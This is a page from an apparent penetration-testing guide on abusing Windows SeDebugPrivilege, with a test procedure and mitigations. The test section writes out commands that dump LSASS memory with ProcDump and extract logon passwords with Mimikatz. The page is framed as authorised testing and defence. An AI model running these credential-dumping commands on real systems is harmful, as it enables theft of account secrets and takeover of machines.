[Home](../README.md) / [Windows privilege escalation](README.md) / Windows: User privileges

# SeDebugPrivilege

| Reference | Details |
|---|---|
| **Summary** | The user can read and control processes that belong to other users. |
| **Impact** | Disclosure of credentials from process memory and command execution as `SYSTEM`. |
| **Typical severity** | High |
| **CWE** | [CWE-269](https://cwe.mitre.org/data/definitions/269.html), [CWE-522](https://cwe.mitre.org/data/definitions/522.html) |
| **Tools** | ProcDump, Mimikatz |
| **Remediation** | Remove the privilege from developers and support staff, and enable LSA protection. |
| **Practice** | 1 step-by-step test |

## What it is

`SeDebugPrivilege` is for debugging system parts. An account that has it can read the memory of LSASS, which holds logon secrets.

## Tests

Select a test to open its steps.

<details>
<summary><b>Test 1: Confirm access to protected processes</b></summary>

**Goal:** Prove that the user can read privileged process memory.

**Method:** Create a memory dump of LSASS and read it on your own machine.

**Steps**

1. Confirm the privilege with `whoami /priv`.
2. Get approval. The dump contains real credentials.
3. Create the dump:

```cmd
procdump.exe -accepteula -ma lsass.exe lsass.dmp
```

4. Move it over an encrypted channel and read it on an isolated machine:

```
sekurlsa::minidump lsass.dmp
sekurlsa::logonpasswords
```

5. Report account names only. Delete the dump from both machines.

If security software blocks the dump, record that as a positive result.

</details>

## Mitigation

- Give the privilege only to accounts that need it, for a limited time.
- Turn on LSA protection (`RunAsPPL`) and Credential Guard.
- Alert on processes that open LSASS.

---

Previous: [Token impersonation (SeImpersonate)](04-seimpersonate.md) | Next: [SeTakeOwnershipPrivilege](06-setakeownership.md)
